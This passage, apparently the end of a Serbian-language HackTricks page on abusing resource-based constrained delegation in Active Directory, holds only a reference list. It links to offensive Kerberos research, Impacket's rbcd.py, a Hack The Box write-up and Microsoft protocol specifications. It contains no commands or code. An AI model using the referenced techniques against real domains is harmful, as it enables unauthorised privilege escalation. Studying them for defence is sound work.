- [4] [Netwrix – Злоупотреба делегирања ограниченог ресурсима](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberos je ubio domen: pregled ofanzivnog Kerberosa](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (zvanično)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Kratak podsetnik za Linux sa novijom sintaksom](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (isključeno LDAP potpisivanje → Kerberos relej do RBCD-a)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Istraživanje RBCD-a između domena i šuma](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Istraživanje RBCD-a između domena i šuma: 2. deo](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacket grana - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Pregled ograničene Kerberos delegacije](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - S4U2Self između domena](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoftove otvorene specifikacije - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Otkrivanje i otklanjanje upotrebe RC4 u Kerberosu](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – detalji o S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Iskorišćavanje RBCD-a pomoću običnog korisničkog naloga](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - Zloupotreba ograničene delegacije bez prelaska protokola kod naloga bez SPN-a](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - Zloupotreba ograničene delegacije bez prelaska protokola kod naloga bez SPN-a](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - S4U2Proxy sa U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - Korišćenje ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Omogućavanje evidentiranja Kerberos događaja](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
